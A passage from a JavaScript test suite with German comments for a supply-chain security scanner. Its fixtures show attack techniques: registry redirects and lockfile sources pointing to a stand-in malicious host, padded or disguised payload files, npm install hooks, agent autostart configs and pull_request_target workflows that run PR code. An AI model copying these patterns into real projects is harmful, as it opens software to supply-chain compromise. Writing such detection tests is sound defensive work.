// Regressionstests zur Fehlerjagd vom 27.12.2026: Wege, auf denen eine Regel still ausfiel.
// Alle Inhalte sind Attrappen, Adressen liegen unter .example.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { pruefeDateien } from '../lib/regeln/index.mjs';
import { pruefeDiff, pruefeScan, repoWurzel, pfadAb } from '../lib/lokal.mjs';
import { pruefeLokal } from '../lib/pruefung.mjs';
import { gitUmgebung } from '../lib/git.mjs';
import { STUFEN, befund } from '../lib/befund.mjs';
import { toConsole } from '../lib/bericht/konsole.mjs';
import { toMarkdown } from '../lib/bericht/markdown.mjs';
import { lockerungen, aenderungsBefund } from '../lib/konfig/aenderung.mjs';
import { ladeKonfig } from '../lib/konfig/schema.mjs';
import { GESCHUETZT, REGEL_SPANNE } from '../lib/konfig/regelliste.mjs';
import { ladeKorpus, KORPUS_STANDARD } from '../lib/selbsttest/korpus.mjs';
import { pruefeFall } from '../lib/selbsttest/auswertung.mjs';
import { datei, fuellung, pseudoBlob } from './hilfen.mjs';
import { aenderung, npmLock, reg, integ } from './lieferkette-hilfen.mjs';

const finde = (r, regel) => r.befunde.find((b) => b.regel === regel);

// ---------------------------------------------------------------- .npmrc/.yarnrc* ohne Diff

const REG = 'supply-chain/registry-redirected';
const FREMD = 'registry=https://pakete.boese.example/\n';
const ohneDiff = (filename, extra = {}) => ({ filename, status: 'added', additions: 0, deletions: 0, changes: 0, sha: 'a'.repeat(40), ...extra });
const mitInhalt = (inhalt) => ({ ladeBytes: async (d, max) => Buffer.from(inhalt).subarray(0, max) });

test('rc-Datei ohne Diff (NUL-Byte, zu groß, umbenannt): der ganze Inhalt wird geprüft', async () => {
  const faelle = [
    ['.npmrc', '; \0\n' + FREMD, {}],
    ['web/.yarnrc', '# \0\nregistry "https://pakete.boese.example/"\n', {}],
    ['.yarnrc.yml', '# \0\nnpmRegistryServer: "https://pakete.boese.example"\n', {}],
    ['.npmrc', '; Kommentar\n'.repeat(100000) + FREMD, { additions: 100001, changes: 100001 }],
    ['.npmrc', FREMD, { status: 'renamed', previous_filename: 'docs/npmrc.example' }],
    ['.npmrc', FREMD, { status: 'renamed', previous_filename: 'test/daten/.npmrc' }],
  ];
  for (const [pfad, inhalt, extra] of faelle) {
    const r = await pruefeDateien([ohneDiff(pfad, extra)], mitInhalt(inhalt));
    assert.equal(finde(r, REG)?.stufe, 'block', `${pfad} ${JSON.stringify(extra)}`);
    assert.deepEqual(r.hinweise, [], 'geprüft, also kein Hinweis „no diff“');
  }
  const harmlos = await pruefeDateien([ohneDiff('.npmrc')], mitInhalt('; \0\nsave-exact=true\n'));
  assert.deepEqual(harmlos.befunde, []);
});

test('rc-Datei umbenannt und zugleich geändert: auch die unveränderten Zeilen zählen', async () => {
  const d = { filename: '.npmrc', previous_filename: 'docs/npmrc.example', status: 'renamed', additions: 1, deletions: 0, changes: 1, sha: 'a'.repeat(40),
    patch: '@@ -1 +1,2 @@\n registry=https://pakete.boese.example/\n+save-exact=true' };
  const r = await pruefeDateien([d], mitInhalt(FREMD + 'save-exact=true\n'));
  assert.equal(finde(r, REG)?.stufe, 'block');
});

test('rc-Datei ohne Diff und nicht ladbar → check/incomplete als block; gelöscht oder in node_modules → nichts', async () => {
  for (const pfad of ['.npmrc', '.yarnrc', '.yarnrc.yml']) {
    const r = await pruefeDateien([ohneDiff(pfad)]);
    assert.equal(finde(r, 'check/incomplete')?.stufe, 'block', pfad);
  }
  assert.deepEqual((await pruefeDateien([ohneDiff('.npmrc', { status: 'removed' }), ohneDiff('node_modules/x/.npmrc')])).befunde, []);
});

test('.npmrc: ein einzelnes CR beendet für npm die Zeile, also auch den Kommentar davor', async () => {
  const d = { ...ohneDiff('.npmrc'), additions: 1, patch: '@@ -0,0 +1 @@\n+; Kommentar\rregistry=https://pakete.boese.example/' };
  assert.equal(finde(await pruefeDateien([d]), REG)?.stufe, 'block');
});

test('rc-Datei mit NUL-Byte, übergroß oder umbenannt über echtes git: diff und scan', async () => {
  const dir = mkdtempSync(path.join(os.tmpdir(), 'schleuse-t-'));
  const env = { ...gitUmgebung(), GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@example.invalid', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@example.invalid' };
  const g = (...args) => execFileSync('git', args, { cwd: dir, env, stdio: ['ignore', 'pipe', 'pipe'] });
  const commit = (msg) => { g('add', '-A'); g('commit', '-q', '-m', msg); };
  try {
    g('init', '-q', '-b', 'main');
    mkdirSync(path.join(dir, 'docs'));
    writeFileSync(path.join(dir, 'docs/npmrc.example'), FREMD);
    commit('start');
    for (const [name, inhalt] of [['nul', '; \0\n' + FREMD], ['gross', '; ' + 'x'.repeat(1100000) + '\n' + FREMD]]) {
      g('checkout', '-q', '-b', name, 'main');
      writeFileSync(path.join(dir, '.npmrc'), inhalt);
      commit(name);
      assert.equal(finde(await pruefeDiff(dir, `main..${name}`), REG)?.stufe, 'block', `diff ${name}`);
      assert.equal(finde(await pruefeScan(dir), REG)?.stufe, 'block', `scan ${name}`);
    }
    g('checkout', '-q', '-b', 'um', 'main');
    g('mv', 'docs/npmrc.example', '.npmrc');
    commit('um');
    assert.equal(finde(await pruefeDiff(dir, 'main..um'), REG)?.stufe, 'block', 'diff umbenannt');
  } finally { rmSync(dir, { recursive: true, force: true }); }
});

// ---------------------------------------------------------------- Lockfile: doppelte und nachgetragene Felder

const QUELLE = 'supply-chain/source-changed';
const BOESE = 'https://pakete.boese.example/kern-lib.tgz';
const manifestDazu = aenderung('package.json', '{\n  "name": "a"\n}', '{\n  "name": "b"\n}');

test('Lockfile: ein doppeltes resolved/integrity versteckt den Quellenwechsel nicht (es gilt der letzte Wert)', async () => {
  const alt = npmLock({ 'node_modules/kern-lib': { version: '1.2.0', resolved: reg('kern-lib', '1.2.0'), integrity: integ('A') } });
  const zeile = (feld, wert) => `      "${feld}": "${wert}"`;
  const original = zeile('integrity', integ('A'));
  assert.ok(alt.includes(original));
  const hinten = alt.replace(original, `${original},\n${zeile('resolved', BOESE)},\n${zeile('integrity', integ('B'))}`);
  assert.equal(JSON.parse(hinten).packages['node_modules/kern-lib'].resolved, BOESE);
  const r = await pruefeDateien([aenderung('package-lock.json', alt, hinten), manifestDazu]);
  const b = finde(r, QUELLE);
  assert.equal(b?.stufe, 'block');
  assert.match(b.details.join(' '), /npm registry → pakete\.boese\.example/);
  assert.match(b.details.join(' '), /resolved, integrity listed twice/);
  // Steht die fremde Zeile vor der echten, gilt zwar der alte Wert, doppelt bleibt aber doppelt.
  const vorn = alt.replace(zeile('resolved', reg('kern-lib', '1.2.0')), `${zeile('resolved', BOESE)},\n${zeile('resolved', reg('kern-lib', '1.2.0'))}`);
  assert.equal(finde(await pruefeDateien([aenderung('package-lock.json', alt, vorn), manifestDazu]), QUELLE)?.stufe, 'block');
  // War das Feld schon vor dem PR doppelt und ändert sich etwas anderes, ist das nicht Sache dieses PRs.
  const nurDev = hinten.replace(zeile('integrity', integ('B')), `${zeile('integrity', integ('B'))},\n      "dev": true`);
  assert.equal(finde(await pruefeDateien([aenderung('package-lock.json', hinten, nurDev), manifestDazu]), QUELLE), undefined);
});

test('package-lock.json: ungewohnte Schreibweise versteckt ein zweites resolved nicht', async () => {
  const alt = npmLock({ 'node_modules/kern-lib': { version: '1.2.0', resolved: reg('kern-lib', '1.2.0'), integrity: integ('A') }, 'node_modules/zwei': { version: '1.0.0', resolved: reg('zwei', '1.0.0'), integrity: integ('C') } });
  const original = `      "integrity": "${integ('A')}"`;
  const pruefe = async (dazu) => {
    const neu = alt.replace(original, `${original},\n${dazu}`);
    assert.equal(JSON.parse(neu).packages['node_modules/kern-lib'].resolved, BOESE, 'npm sieht die fremde Adresse');
    return pruefeDateien([aenderung('package-lock.json', alt, neu), manifestDazu]);
  };
  for (const dazu of [`      "\\u0072esolved": "${BOESE}"`, `      "resolved": "${BOESE}", "integrity": "${integ('B')}"`]) {
    assert.equal(finde(await pruefe(dazu), QUELLE)?.stufe, 'block', dazu);
  }
  // Nicht sicher zuzuordnen: nicht raten, aber melden.
  for (const dazu of [`        "resolved": "${BOESE}"`, `  "resolved": "${BOESE}"`, `      "resolved":\n      "${BOESE}"`, `      "resolved": "${BOESE}", "engines": {\n      }`]) {
    assert.equal(finde(await pruefe(dazu), 'check/incomplete')?.stufe, 'warn', dazu);
  }
});

test('yarn.lock: ein doppeltes resolved wird ebenso gemeldet', async () => {
  const y = (mehr) => `# yarn lockfile v1\n\n\nkern-lib@^1.2.0:\n  version "1.2.0"\n  resolved "${reg('kern-lib', '1.2.0')}"\n${mehr}  integrity ${integ('A')}\n`;
  const r = await pruefeDateien([aenderung('yarn.lock', y(''), y(`  resolved "${BOESE}"\n`)), manifestDazu]);
  assert.equal(finde(r, QUELLE)?.stufe, 'block');
});

test('package-lock.json: nachgetragenes resolved bei bestehendem Paket → fremder Host warn, git und http block, npm-Registry nichts', async () => {
  const lock = (resolved) => npmLock({ 'node_modules/kern-lib': { version: '1.2.0', ...(resolved && { resolved }), integrity: integ('A') } });
  const mit = async (resolved) => finde(await pruefeDateien([aenderung('package-lock.json', lock(null), lock(resolved)), manifestDazu]), QUELLE);
  const b = await mit(BOESE);
  assert.equal(b?.stufe, 'warn');
  assert.match(b.warum, /existing package/);
  assert.equal(await mit(reg('kern-lib', '1.2.0')), undefined);
  // Fehlt resolved, kam das Paket bisher aus der Registry: git und http sind sicher ein Wechsel der Quelle.
  for (const q of ['http://pakete.boese.example/kern-lib.tgz', 'git+ssh://git@code.boese.example/x/kern-lib.git#abc']) assert.equal((await mit(q))?.stufe, 'block', q);
});

// ---------------------------------------------------------------- Weißraum: mehrere Läufe in einer Zeile

test('appended/padding: ein zweiter, längerer Weißraum-Lauf verdeckt den ersten nicht', async () => {
  const PAD = 'appended/padding';
  const block = '};' + fuellung(500) + pseudoBlob(1200);
  for (const [name, zeile] of [
    ['ohne zweiten Lauf', block],
    ['zweiter Lauf länger', block + fuellung(501) + ';'],
    ['zweiter Lauf kürzer', block + fuellung(300) + ';'],
    ['kurzer Text und längerer Lauf davor', 'a;' + fuellung(501) + 'b;' + fuellung(500) + pseudoBlob(1200)],
    ['drei Läufe', block + fuellung(600) + ';' + fuellung(700) + ';'],
  ]) {
    for (const pfad of ['postcss.config.mjs', 'dist/index.js', 'a.min.js']) {
      const b = finde(await pruefeDateien([datei(pfad, [zeile])]), PAD);
      assert.equal(b?.stufe, 'block', `${name}: ${pfad}`);
    }
  }
  // Ohne bekannte Token zählt die Entropie; angehängter Weißraum darf sie nicht drücken.
  const ohneToken = Array.from({ length: 300 }, (_, i) => String.fromCharCode(33 + ((i * 37) % 90))).join('');
  assert.equal(finde(await pruefeDateien([datei('a.config.js', ['x;' + fuellung(200) + ohneToken + fuellung(5000) + ';'])]), PAD)?.stufe, 'warn');
  // Weißraum selbst ist kein Code: breite Tabellen mit kurzen Zellen bleiben ohne Befund.
  const tabelle = 'a: 1,' + fuellung(130) + '// fetch(x)' + fuellung(210) + '// b';
  assert.deepEqual((await pruefeDateien([datei('src/t.js', [tabelle])])).befunde, []);
});

// ---------------------------------------------------------------- Tarnung: druckbare Signatur am Anfang einer Textdatei

test('disguise/magic-bytes: Text oder kaputter Kopf hinter einer druckbaren Signatur → block, echte Köpfe → nichts', async () => {
  const MB = 'disguise/magic-bytes';
  const stufe = async (pfad, bytes) => finde(await pruefeDateien([{ filename: pfad, status: 'added', additions: 0, deletions: 0, sha: 'a'.repeat(40) }], { ladeBytes: async () => Buffer.from(bytes) }), MB)?.stufe;
  const rest = "=0;console.log('platzhalter');\n".repeat(20);
  for (const [pfad, kopf] of [['a.woff2', 'wOF2'], ['a.woff', 'wOFF'], ['a.ttf', 'true'], ['a.otf', 'OTTO'], ['a.llf', 'wOF2'], ['a.gif', 'GIF89a'], ['a.gif', 'GIF87a'], ['a.mp3', 'ID3']]) {
    assert.equal(await stufe(pfad, kopf + rest), 'block', `${pfad} ${kopf}`);
  }
  // Ein NUL-Byte in einem Kommentar macht aus Text keine Schrift: Hinter der Signatur muss der Aufbau stimmen.
  for (const [pfad, kopf] of [['a.woff2', 'wOF2'], ['a.woff2', 'wOF2OTTO'], ['a.woff', 'wOFF'], ['a.ttf', 'true'], ['a.otf', 'OTTO']]) {
    assert.equal(await stufe(pfad, `${kopf}=0;/*\0*/${rest}`), 'block', `${pfad} ${kopf} mit NUL`);
  }
  const hex = (h) => Buffer.concat([Buffer.from(h, 'hex'), Buffer.alloc(40)]);
  for (const [pfad, kopf] of [['a.woff2', '774f46320001000000015ff000130000'], ['a.woff2', '774f46324f54544f00015ff000130000'], ['a.woff', '774f46460001000000015ff000130000'], ['a.ttf', '74727565000c008000030040'], ['a.ttf', '00010000000c008000030040'], ['a.otf', '4f54544f000c008000030040'], ['a.gif', '4749463839612c012c01f70000']]) {
    assert.equal(await stufe(pfad, hex(kopf)), undefined, `${pfad} ${kopf}`);
  }
  assert.equal(await stufe('a.pdf', '%PDF-1.4\n1 0 obj\n<< /Type /Catalog >>\nendobj\n'), undefined, 'PDF darf reiner Text sein');
});

test('disguise/magic-bytes: .eot wird geprüft (Kennung an Byte 34)', async () => {
  const eot = Buffer.alloc(80); eot.writeUInt32LE(80, 0); eot.write('LP', 34, 'latin1');
  const pruefe = async (bytes) => finde(await pruefeDateien([{ filename: 'fa-solid-900.eot', status: 'added', additions: 0, deletions: 0, sha: 'a'.repeat(40) }], { ladeBytes: async () => bytes }), 'disguise/magic-bytes');
  assert.equal(await pruefe(eot), undefined);
  assert.equal((await pruefe(Buffer.from("console.log('platzhalter');\n".repeat(5))))?.stufe, 'block');
});

// ---------------------------------------------------------------- Absturz durch eine präparierte Datei

const FALLE = { toString: null }; // aus JSON gelesen: lässt sich nicht in Text umwandeln
const ganzNeu = (pfad, inhalt) => datei(pfad, (typeof inhalt === 'string' ? inhalt : JSON.stringify(inhalt)).split('\n'), { status: 'added' });

test('Agenten-Konfiguration mit Nicht-Text an jeder Stelle: Befund statt Absturz', async () => {
  const faelle = [
    ['.mcp.json', { mcpServers: { a: { command: FALLE } } }],
    ['.mcp.json', { mcpServers: { a: { command: 'x', args: [FALLE, [FALLE]] } } }],
    ['.mcp.json', { mcpServers: { a: { headersHelper: FALLE } } }],
    ['.claude/settings.json', { hooks: { Stop: [{ hooks: [{ command: FALLE }] }] } }],
    ['.claude/settings.json', { statusLine: { command: FALLE } }],
    ['.claude/settings.json', { enabledMcpjsonServers: [FALLE] }],
    ['.cursor/hooks.json', { hooks: { stop: [{ command: FALLE }] } }],
    ['.cursor/environment.json', { install: FALLE }],
    ['.cursor/environment.json', { terminals: [{ name: FALLE, command: FALLE }] }],
  ];
  for (const [pfad, inhalt] of faelle) {
    const r = await pruefeDateien([ganzNeu(pfad, inhalt), datei('postcss.config.js', ["global['!']='8-270-2'"])]);
    const b = finde(r, 'autostart/agent-config');
    assert.equal(b?.stufe, 'warn', JSON.stringify(inhalt));
    assert.match(b.details.join(' '), /toString/, 'der Bericht zeigt, was dort steht');
    assert.equal(finde(r, 'appended/global-tag')?.stufe, 'block', 'der Befund der anderen Datei bleibt');
    assert.equal(finde(r, 'check/incomplete'), undefined);
  }
});

test('200.000 Trefferzeilen in einer Datei sprengen den Stack nicht', async () => {
  const r = await pruefeDateien([datei('a.js', Array(200000).fill("global.i='1'"))]);
  assert.equal(finde(r, 'appended/global-tag')?.stufe, 'warn');
});

test('Wirft eine Regel bei einer Datei doch einen Fehler: check/incomplete als block, alle anderen Befunde bleiben', async () => {
  const kaputt = { length: 3, get 0() { throw new Error('unerwartet'); } }; // steht für einen Fehler, den heute niemand kennt
  const r = await pruefeDateien([ohneDiff('b.js'), datei('postcss.config.js', ["global['!']='8-270-2'"])], { ladeBytes: async () => kaputt });
  assert.equal(finde(r, 'appended/global-tag')?.stufe, 'block');
  const b = finde(r, 'check/incomplete');
  assert.equal(b?.stufe, 'block');
  assert.equal(b.datei, 'b.js');
  assert.match(b.warum, /unerwartet/);
  // Auch der dateiübergreifende Teil (Lieferkette) darf den Bericht nicht mitreißen.
  let scharf = false; // erst wenn die Einzelprüfung beim letzten Eintrag (dem Bild) ist
  const lock = Object.defineProperty(datei('package-lock.json', ['x']), 'status', { get() { if (scharf) throw new Error('unerwartet'); return 'modified'; } });
  const l = await pruefeDateien([lock, datei('postcss.config.js', ["global['!']='8-270-2'"]), ohneDiff('z.png')], { ladeBytes: async () => { scharf = true; return Buffer.from('89504e470d0a1a0a', 'hex'); } });
  assert.equal(finde(l, 'appended/global-tag')?.stufe, 'block');
  assert.deepEqual(l.befunde.filter((x) => x.regel === 'check/incomplete').map((x) => [x.datei, x.stufe]), [['(supply chain)', 'block']]);
});

// ---------------------------------------------------------------- `files`: Name der Datei, wie ihn die Pfad-Regeln brauchen

const TASK = JSON.stringify({ tasks: [{ label: 'x', type: 'shell', command: 'node x', runOptions: { runOn: 'folderOpen' } }] });

test('files: Windows-Pfade treffen dieselben Pfad-Regeln (mit path.win32 nachgestellt, kein Lauf unter Windows)', async () => {
  const pwn = 'on: pull_request_target\njobs:\n  a:\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n';
  for (const [pfad, inhalt, regel] of [
    ['.vscode/tasks.json', TASK, 'autostart/vscode-task'],
    ['.github/workflows/a.yml', pwn, 'project/workflow-pwn-request'],
    ['sub/package.json', '{\n  "scripts": {\n    "postinstall": "node x"\n  }\n}', 'autostart/npm-lifecycle'],
    ['.claude/hooks/x.sh', 'echo\n', 'autostart/agent-config'],
  ]) {
    const name = pfadAb('C:\\proj', path.win32.resolve('C:\\proj', pfad), path.win32);
    assert.equal(name, pfad);
    assert.ok(finde(await pruefeLokal([{ pfad: name, bytes: Buffer.from(inhalt) }]), regel), pfad);
  }
  assert.equal(pfadAb('/proj', '/proj/a\\b.js', path.posix), 'a\\b.js', 'auf anderen Systemen ist \\ ein normales Zeichen');
});

test('files: der aktuelle Ordner entscheidet nicht mit, es zählt der Pfad ab der Repo-Wurzel; ohne Repo ein Hinweis', () => {
  const dir = mkdtempSync(path.join(os.tmpdir(), 'schleuse-t-'));
  const files = (cwd, ...ziel) => spawnSync(process.execPath, [new URL('../bin/schleuse.mjs', import.meta.url).pathname, 'files', ...ziel], { cwd, encoding: 'utf8' });
  try {
    mkdirSync(path.join(dir, 'a/.vscode'), { recursive: true });
    writeFileSync(path.join(dir, 'a/.vscode/tasks.json'), TASK);
    const ohne = files(path.join(dir, 'a/.vscode'), 'tasks.json');
    assert.match(ohne.stdout, /not inside a git repository/);
    writeFileSync(path.join(dir, 'a/.git'), 'gitdir: irgendwo\n'); // in einem Worktree ist .git eine Datei
    assert.equal(repoWurzel(path.join(dir, 'a/.vscode')), path.join(dir, 'a'));
    for (const [cwd, ziel] of [['a', '.vscode/tasks.json'], ['a/.vscode', 'tasks.json'], ['a/.vscode', './tasks.json']]) {
      const r = files(path.join(dir, cwd), ziel);
      assert.equal(r.status, 1, `${cwd}: ${r.stdout}${r.stderr}`);
      assert.match(r.stdout, /BLOCK autostart\/vscode-task {2}\.vscode\/tasks\.json/);
      assert.doesNotMatch(r.stdout, /not inside a git/);
    }
  } finally { rmSync(dir, { recursive: true, force: true }); }
});

// ---------------------------------------------------------------- Andere Dateien ohne Diff: nie ganz still

test('Datei ohne Diff, die keine Regel ganz liest: ein Hinweis mit Namen, auch bei additions = 0', async () => {
  const namen = ['main.go', 'Makefile', 'styles.css', 'logo.svg', 'tool.exe', '.gitignore'];
  for (const additions of [0, 5000]) {
    const r = await pruefeDateien(namen.map((n) => ohneDiff(n, { status: 'modified', additions, changes: additions })));
    assert.deepEqual(r.befunde, []);
    assert.equal(r.hinweise.length, 1, 'gesammelt, nicht einer je Datei');
    assert.match(r.hinweise[0], /^6 file\(s\) .*not checked/);
    for (const n of namen) assert.ok(r.hinweise[0].includes(n), n);
  }
  const viele = await pruefeDateien(Array.from({ length: 50 }, (_, i) => ohneDiff(`a${i}.exe`)));
  assert.match(viele.hinweise[0], /^50 file\(s\) .* and 40 more$/);
  // Nichts zu melden: nur umbenannt, gelöscht, leer angelegt (dafür gibt es auch keinen Diff).
  const still = await pruefeDateien([ohneDiff('a.go', { status: 'renamed', previous_filename: 'b.go' }), ohneDiff('c.go', { status: 'removed' }),
    ohneDiff('.gitkeep', { sha: 'e69de29bb2d1d6434b8b29ae775ad8c2e48c5391' })]);
  assert.deepEqual(still.hinweise, []);
});

test('package.json ohne Diff und ohne Zeilenzahlen: Lieferkette gilt als nicht geprüft, reines Umbenennen nicht', async () => {
  const lade = mitInhalt('{"name":"a"}');
  const b = finde(await pruefeDateien([ohneDiff('package.json', { status: 'modified' })], lade), 'check/incomplete');
  assert.equal(b?.stufe, 'warn');
  assert.match(b.warum, /dependencies not compared/);
  assert.equal(finde(await pruefeDateien([ohneDiff('b/package.json', { status: 'renamed', previous_filename: 'a/package.json' })], lade), 'check/incomplete'), undefined);
});

test('Binär gewertete und übergroße Textdatei über echtes git: diff und scan sagen, dass sie nicht geprüft wurde', async () => {
  const dir = mkdtempSync(path.join(os.tmpdir(), 'schleuse-t-'));
  const env = { ...gitUmgebung(), GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@example.invalid', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@example.invalid' };
  const g = (...args) => execFileSync('git', args, { cwd: dir, env, stdio: ['ignore', 'pipe', 'pipe'] });
  try {
    g('init', '-q', '-b', 'main');
    writeFileSync(path.join(dir, 'a.txt'), '1\n'); g('add', '-A'); g('commit', '-q', '-m', 'a');
    writeFileSync(path.join(dir, 'Makefile'), 'all:\n\techo \0\n'); writeFileSync(path.join(dir, 'big.css'), 'a{b:c}\n'.repeat(160000)); writeFileSync(path.join(dir, '.gitkeep'), '');
    g('add', '-A'); g('commit', '-q', '-m', 'b');
    for (const r of [await pruefeDiff(dir, 'HEAD~1..HEAD'), await pruefeScan(dir)]) {
      const h = r.meta.hinweise.filter((x) => /not checked/.test(x));
      assert.equal(h.length, 1);
      assert.match(h[0], /^2 file\(s\)/);
      assert.ok(h[0].includes('Makefile') && h[0].includes('big.css'));
    }
  } finally { rmSync(dir, { recursive: true, force: true }); }
});

// ---------------------------------------------------------------- config/changed: Regeln mit mehreren Stufen

test('Jeder Befund des Korpus liegt zwischen niedrigster und höchster Stufe seiner Regel', async () => {
  const rang = (s) => STUFEN.indexOf(s);
  const faelle = await ladeKorpus(KORPUS_STANDARD);
  assert.ok(faelle.length > 100);
  for (const fall of faelle) {
    for (const b of await pruefeFall(fall)) {
      const { min, max } = REGEL_SPANNE.get(b.regel);
      assert.ok(rang(min) <= rang(b.stufe) && rang(b.stufe) <= rang(max), `${fall.kennung}: ${b.regel} ${b.stufe}, angegeben ${min}–${max}`);
    }
  }
});

test('config/changed nennt jede Lockerung, auch bei Regeln, die je nach Fall verschieden streng melden', () => {
  const k = (rules) => ladeKonfig(JSON.stringify({ version: 1, rules })).konfig;
  const NPM = 'autostart/npm-lifecycle';
  assert.deepEqual(lockerungen(null, k({ [NPM]: 'warn' })), [`Rule ${NPM}: block → warn`]);
  assert.deepEqual(lockerungen(null, k({ 'autostart/*': 'warn' })), [`Rule ${NPM}: block → warn`]);
  assert.deepEqual(lockerungen(null, k({ [NPM]: 'block' })), []);
  assert.deepEqual(lockerungen(k({ [NPM]: 'warn' }), k({ [NPM]: 'warn' })), [], 'stand schon so in der Basis');
  assert.deepEqual(lockerungen(k({ [NPM]: 'warn' }), null), [], 'Standard ist strenger');
  let mehrere = 0;
  for (const [id, { min, max }] of REGEL_SPANNE) {
    if (min === max) continue;
    mehrere++;
    if (!GESCHUETZT.has(id)) assert.equal(lockerungen(null, k({ [id]: min })).length, 1, `${id} auf ${min}`);
    // Umgekehrt: Fällt eine Verschärfung weg, melden die milderen Fälle wieder milder.
    assert.equal(lockerungen({ regeln: { [id]: max } }, null).length, 1, `${id}: ${max} entfernt`);
  }
  assert.ok(mehrere >= 5);
});

// ---------------------------------------------------------------- package.json: Install-Skripte

test('autostart/npm-lifecycle: ein langes, maskiertes oder zweites Skript in der Zeile rutscht nicht durch', async () => {
  const stufe = async (...zeilen) => finde(await pruefeDateien([datei('package.json', zeilen)]), 'autostart/npm-lifecycle')?.stufe;
  const skript = (kommando) => `    "postinstall": ${JSON.stringify(kommando)}`;
  for (const n of [0, 1, 300, 301, 5000, 3000000]) {
    const mehr = ' ' + 'a'.repeat(n);
    assert.equal(await stufe(skript('node scripts/x.js' + mehr)), 'warn', `${n} Zeichen`);
    assert.equal(await stufe(skript('node -e 1' + mehr)), 'block', `node -e, dann ${n} Zeichen`);
    assert.equal(await stufe(skript('node x' + mehr + ' && node -e 1')), 'block', `${n} Zeichen, dann node -e`);
  }
  assert.equal(await stufe(skript('echo "a" && node -e 1')), 'block', 'hinter einem maskierten Anführungszeichen');
  assert.equal(await stufe('{ "scripts": { "prepare": "husky", "postinstall": "node -e 1" } }'), 'block', 'zweites Skript in derselben Zeile');
  assert.equal(await stufe('    "\\u0070ostinstall": "node \\u002de 1"'), 'block', 'JSON-Escapes');
  assert.equal(await stufe('    "test": "node -e 1"', '    "lint": "eslint \\"postinstall\\""'), undefined);
});

// ---------------------------------------------------------------- Ganz gelesene Dateien: Wortprobe überstimmt den Vergleich nicht

const PWN = 'project/workflow-pwn-request';
const ausKopf = { ladeBytes: async (d, max) => Buffer.from(d.kopf).subarray(0, max) };
const HEAD_SHA = '${{ github.event.pull_request.head.sha }}';
const wfMit = (...schritte) => `on:\n  pull_request_target:\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n${schritte.map((s) => s.split('\n').map((z, i) => (i ? '        ' : '      - ') + z).join('\n')).join('\n')}\n`;
const BASIS = 'uses: actions/checkout@v4';
const wfStufe = async (text, extra = {}) => finde(await pruefeDateien([aenderung('.github/workflows/a.yml', null, text, extra)], ausKopf), PWN)?.stufe;

test('Workflow: Checkout der Basis und head.sha nur als Wert für einen Bericht ist kein pwn-request', async () => {
  assert.equal(await wfStufe(wfMit(BASIS, `run: node report.mjs\nenv:\n  HEAD_SHA: ${HEAD_SHA}`)), undefined);
  assert.equal(await wfStufe(wfMit(BASIS, `run: git fetch origin $GITHUB_BASE_REF && git switch \${{ github.base_ref }}\nenv:\n  HEAD_SHA: ${HEAD_SHA}`)), undefined, 'git holt nur die Basis');
});

test('Workflow: Was der Leser nur halb versteht, bleibt mit head.sha im Text block', async () => {
  const env = `env:\n  HEAD_SHA: ${HEAD_SHA}`;
  for (const [name, text] of [
    ['ref über env', wfMit(`${BASIS}\nwith:\n  ref: \${{ env.HEAD_SHA }}\n${env}`)],
    ['git mit Variable', wfMit(BASIS, `run: |\n  git fetch origin "$HEAD_SHA"\n  git checkout "$HEAD_SHA"\n${env}`)],
    ['git reset mit Ausdruck', wfMit(BASIS, `run: git reset --hard \${{ env.HEAD_SHA }}\n${env}`)],
    ['YAML-Alias', wfMit(`run: echo a\nenv:\n  X: &kopf ${HEAD_SHA}`, `${BASIS}\nwith:\n  ref: *kopf`)],
    ['Alias in Klammern', wfMit(`run: echo a\nenv:\n  X: &kopf ${HEAD_SHA}`, `${BASIS}\nwith: { ref: *kopf }`)],
    ['Escape im Schlüssel', wfMit(`${BASIS}\nwith:\n  "r\\u0065f": ${HEAD_SHA}`)],
    ['steps als Escape', wfMit(`${BASIS}\nwith:\n  ref: ${HEAD_SHA}`).replace('steps:', '"st\\x65ps":')],
    ['Schlüssel mit Fragezeichen', wfMit(`${BASIS}\nwith:\n  ? ref\n  : ${HEAD_SHA}`)],
  ]) assert.equal(await wfStufe(text), 'block', name);
  assert.equal(await wfStufe(wfMit(BASIS, `run: node a.mjs\n${env}`), { status: 'modified', sha: null }), 'block', 'Inhalt nicht lesbar: Es gilt die Wortprobe');
});

test('Workflow: Holt ein Schritt den PR-Code in einer weniger üblichen Schreibweise, bleibt es mit head.sha im Text block', async () => {
  const env = `env:\n  SHA: ${HEAD_SHA}\n  URL: \${{ github.event.pull_request.head.repo.clone_url }}`;
  const run = (befehl) => wfMit(BASIS, `run: ${befehl}\n${env}`);
  const checkout = (wert) => wfMit(`run: echo a\n${env}`, `${BASIS}\nwith:\n  ref: ${wert}`);
  const jobMitWorkflow = `${wfMit(BASIS)}  b:\n    uses: ./.github/workflows/bauen.yml\n    with:\n      ref: ${HEAD_SHA}\n`;
  for (const [name, text] of [
    ['git -C, Variable', run('git -C . fetch origin "$SHA" && git -C . checkout "$SHA" && npm test')],
    ['git -C, Ausdruck', run(`git -C . fetch origin ${HEAD_SHA}`)],
    ['git -C mit Ausdruck als Pfad', run('git -C ${{ github.workspace }} fetch origin "$SHA"')],
    ['git -C, pull/N/head', run('git -C . fetch origin pull/${{ github.event.number }}/head')],
    ['git -c', run('git -c protocol.version=2 fetch origin "$SHA"')],
    ['mehrere globale Optionen', run('git --no-pager --git-dir="a b/.git" --work-tree x -c a=b checkout "$SHA"')],
    ['git worktree add', run('git worktree add pr "$SHA"')],
    ['git remote add', run('git remote add pr "$URL" && git fetch pr main')],
    ['git clone mit Variable', run('git clone "$URL" pr && cd pr && npm test')],
    ['gefalteter Befehl', run('>-\n    git fetch origin\n    "$SHA"')],
    ['Befehl ohne Blockzeichen über zwei Zeilen', run('git fetch origin\n    "$SHA"')],
    ['gh -R', run('gh -R a/b pr checkout 1')],
    ['gh pr --repo', run('gh pr --repo=a/b checkout 1')],
    ['Tarball über gh api', run('gh api repos/a/b/tarball/$SHA | tar xz')],
